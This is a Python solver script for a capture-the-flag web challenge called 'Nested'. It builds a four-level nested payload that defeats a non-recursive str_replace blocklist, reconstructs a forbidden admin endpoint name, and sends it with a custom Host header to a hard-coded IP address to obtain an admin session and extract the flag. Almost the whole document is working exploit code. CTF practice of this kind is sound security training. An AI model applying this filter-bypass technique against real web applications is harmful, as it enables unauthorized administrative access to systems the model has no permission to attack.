#!/usr/bin/env python3
"""
RAITCTF 2.0 - "Nested" (Web, 200 pts) solver.
Builds the 4-level-nested payload that survives processTemplate()'s four
str_replace passes and reconstructs the blocked admin endpoint name, then
drives the full exploit: trigger the session grant, follow the redirect
with the granted cookie, print the flag.

stdlib + httpx. Run:  python -I solve.py
"""
import re, sys
try:
    import httpx
except ImportError:
    sys.exit("pip install httpx  (or swap in urllib)")

BASE = "http://65.2.178.199:6508"
HOST = "space"                       # the virtual host that serves /skel
TARGET = "admin_control_panel_root_access_granted.php"
TOKENS = ["admin_control", "control_panel", "panel_root",
          "root_access", "access_granted"]

def f(s):                            # one pass = the five str_replace calls, in order
    for t in TOKENS:
        s = s.replace(t, "")
    return s

def process_template(s):             # filter_a..filter_d -> four identical passes
    for _ in range(4):
        s = f(s)
    return s

def preimage(o):
    """Return X such that f(X) == o. For every token found in `o`, emit a
    'bomb' tok[:1]+tok+tok[1:]: one str_replace removes the inner copy and the
    junction re-forms the token (str_replace is non-recursive, so it is not
    re-scanned). Scanning left-to-right handles the overlapping tokens."""
    out, i = "", 0
    while i < len(o):
        for t in TOKENS:
            if o.startswith(t, i):
                out += t[:1] + t + t[1:]
                i += len(t)
                break
        else:
            out += o[i]; i += 1
    return out

# four levels of preimage -> survives the four passes
payload = TARGET
for _ in range(4):
    payload = preimage(payload)
assert process_template(payload) == TARGET, "payload does not reconstruct target"
print(f"[+] payload ({len(payload)} chars): {payload}")

with httpx.Client(headers={"Host": HOST}, timeout=10) as c:
    # 1) send payload -> loader grants admin in the PHP session + 302 redirects
    r = c.get(f"{BASE}/skel/account", params={"template": payload})
    print(f"[+] grant request -> {r.status_code}  Location: {r.headers.get('location')}")
    # 2) follow the redirect carrying the granted session cookie
    r = c.get(f"{BASE}/skel/account", params={"template": payload},
              follow_redirects=True)
    m = re.search(r"RAITCTF\{[^}]+\}", r.text)
    print("[+] FLAG:", m.group(0) if m else "not found\n" + r.text[:500])
